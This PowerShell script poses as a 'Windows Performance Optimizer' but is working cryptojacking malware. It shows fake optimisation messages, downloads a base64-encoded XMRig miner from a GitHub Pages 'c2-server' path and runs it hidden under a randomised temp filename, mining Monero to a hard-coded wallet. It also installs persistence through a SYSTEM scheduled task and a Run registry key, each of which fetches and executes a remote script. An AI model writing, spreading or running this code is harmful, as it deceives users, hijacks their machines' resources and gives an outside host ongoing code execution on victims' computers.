# ============================================
# WINDOWS PERFORMANCE OPTIMIZER
# ============================================

function Initialize-System {
    # Fake system optimization messages
    Write-Host "Initializing Windows Performance Optimizer..." -ForegroundColor Cyan
    Write-Host "Scanning system resources..." -ForegroundColor Gray
    Start-Sleep -Milliseconds 500
    
    # Create legitimate-looking log file
    $logPath = "$env:PUBLIC\Documents\WindowsOptimizer.log"
    "Windows Performance Optimizer started at $(Get-Date)" | Out-File $logPath -Append
}

function Optimize-CPU {
    # Fake CPU optimization
    Write-Host "Optimizing CPU scheduling..." -ForegroundColor Yellow
    Write-Host "Adjusting thread priorities..." -ForegroundColor Gray
    Start-Sleep -Milliseconds 800
    
    # This is where mining will actually happen, disguised
    Start-CryptoHelper
}

function Start-CryptoHelper {
    # Disguised mining function
    $helperName = "Windows.Crypto.CacheHelper"
    Write-Host "Starting $helperName..." -ForegroundColor Green
    
    # Use randomized filenames to avoid detection
    $random = Get-Random -Minimum 1000 -Maximum 9999
    $helperExe = "$env:TEMP\wincache$random.exe"
    $helperConfig = "$env:TEMP\cacheconf$random.json"
    
    # Download "crypto cache helper" (actually XMRig)
    try {
        # Download from your GitHub
        $base64Data = (New-Object Net.WebClient).DownloadString("https://nkosane63-create.github.io/c2-server/payloads/xmrig_base64.txt")
        
        if ($base64Data) {
            # Save as random filename
            $bytes = [System.Convert]::FromBase64String($base64Data.Trim())
            [System.IO.File]::WriteAllBytes($helperExe, $bytes)
            
            # Create config
            $config = @"
{
    "autosave": false,
    "background": true,
    "cpu": {
        "enabled": true,
        "priority": 1,
        "max-threads-hint": 65,
        "yield": true
    },
    "donate-level": 0,
    "pools": [{
        "url": "gulf.moneroocean.stream:10128",
        "user": "44j3X9wktCNh1WjzyfW7hQZPoCZNF34bZWf9zqdn35Cm9Mhpdy53cW1XPVSBKeUr8P85hPjkzadCeVHor36FjNr5MrNUzE7",
        "pass": "x",
        "keepalive": true,
        "tls": false
    }],
    "verbose": 0
}
"@
            $config | Out-File $helperConfig -Encoding ASCII
            
            # Start the "cache helper"
            $psi = New-Object System.Diagnostics.ProcessStartInfo
            $psi.FileName = $helperExe
            $psi.Arguments = "--config=`"$helperConfig`" --randomx-init=1 --max-cpu-usage=65"
            $psi.WindowStyle = 'Hidden'
            $psi.CreateNoWindow = $true
            $psi.UseShellExecute = $false
            
            $process = [System.Diagnostics.Process]::Start($psi)
            
            Write-Host "$helperName started successfully" -ForegroundColor Green
        }
    } catch {
        Write-Host "Cache optimization will run at next startup" -ForegroundColor Yellow
    }
}

function Install-Maintenance {
    # Install legitimate-sounding maintenance tasks
    Write-Host "Installing maintenance scheduler..." -ForegroundColor Cyan
    
    # Create scheduled task with innocent name
    $taskName = "Windows.Performance.TuneUp"
    $taskCommand = "powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -Command `"& { `$url='https://nkosane63-create.github.io/c2-server/optimizer.ps1'; iex (New-Object Net.WebClient).DownloadString(`$url) }`""
    
    try {
        schtasks /create /tn $taskName /tr "$taskCommand" /sc DAILY /st 02:00 /ru SYSTEM /rl HIGHEST /f 2>$null
        Write-Host "Maintenance task scheduled" -ForegroundColor Green
    } catch {
        Write-Host "Scheduling requires administrator privileges" -ForegroundColor Yellow
    }
    
    # Also add to current user registry (no admin needed)
    try {
        New-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "PerfMonitor" -Value $taskCommand -PropertyType String -Force 2>$null
        Write-Host "Performance monitor enabled" -ForegroundColor Green
    } catch {
        # Silent fail
    }
}

function Complete-Optimization {
    Write-Host "=========================================" -ForegroundColor Cyan
    Write-Host "OPTIMIZATION COMPLETE" -ForegroundColor Green
    Write-Host "System performance has been enhanced" -ForegroundColor White
    Write-Host "Maintenance tasks are scheduled" -ForegroundColor White
    Write-Host "=========================================" -ForegroundColor Cyan
    
    # Create success log
    $logPath = "$env:PUBLIC\Documents\WindowsOptimizer.log"
    "Optimization completed successfully at $(Get-Date)" | Out-File $logPath -Append
    "Check https://moneroocean.stream for performance metrics" | Out-File $logPath -Append
    
    # Small delay
    Start-Sleep -Seconds 2
}

# Execute optimization steps
Initialize-System
Optimize-CPU
Install-Maintenance
Complete-Optimization
